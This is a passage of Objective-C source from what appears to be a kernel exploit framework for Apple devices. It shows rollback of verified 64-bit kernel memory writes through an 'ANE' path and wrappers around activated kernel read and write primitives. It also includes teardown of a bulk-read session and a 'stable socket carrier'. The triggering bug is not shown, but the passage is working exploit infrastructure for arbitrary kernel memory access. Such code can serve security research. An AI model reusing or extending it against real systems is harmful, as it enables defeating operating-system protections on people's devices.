        while (index != NSNotFound) {
            uint64_t wordAddress = shadowStart + index * sizeof(uint64_t);
            NSError *oneError = nil;
            BOOL issued = [self write64ExactAtAddress:wordAddress
                                                value:originalWords[index]
                                                error:&oneError];
            uint64_t observed = 0;
            BOOL verified = issued &&
                [self aneRead64AtAddress:wordAddress value:&observed
                                error:&oneError] &&
                observed == originalWords[index];
            if (!verified) {
                rolledBack = NO;
                if (!rollbackError) rollbackError = oneError;
            }
            index = [attempted indexLessThanIndex:index];
        }
        return [self fail:[NSString stringWithFormat:
            @"ANE write failed (%@); rollback=%@%@",
            operationError.localizedDescription ?: @"unknown",
            rolledBack ? @"succeeded" : @"failed",
            rollbackError ? [NSString stringWithFormat:@" (%@)",
                rollbackError.localizedDescription] : @""]
                         code:75 error:error];
    }
    return YES;
}

- (BOOL)readAtAddress:(uint64_t)address
               output:(void *)output
                 size:(size_t)size
                error:(NSError **)error {
    if (!_readPrimitive) {
        return [self fail:@"kernel read requested before activation"
                         code:99 error:error];
    }
    return _readPrimitive(self, address, output, size, error);
}

- (BOOL)writeAtAddress:(uint64_t)address
                 input:(const void *)input
                  size:(size_t)size
                 error:(NSError **)error {
    if (!_writePrimitive) {
        return [self fail:@"kernel write requested before activation"
                         code:99 error:error];
    }
    return _writePrimitive(self, address, input, size, error);
}

- (BOOL)quiesceTransportWithTimeout:(NSTimeInterval)timeout
                              error:(NSError **)error {
    return [_transport drainPendingUnloadsWithTimeout:timeout error:error];
}

- (BOOL)endBulkSessionIfActiveWithError:(NSError **)error {
    // Only the demo target links the bulk implementation. The common context
    // owns the active bit so public teardown is a no-op, while demo teardown
    // still restores both cache pointers before ANE stops.
    return !_bulk.active || [self endBulkReadSessionWithError:error];
}

- (BOOL)teardownWithError:(NSError **)error {
    if (![self endBulkSessionIfActiveWithError:error]) return NO;
    if (_socket.active &&
        ![self closeStableSocketCarrierWithError:error]) return NO;
    _readPrimitive = NULL;
    _writePrimitive = NULL;
    return YES;
}

@end
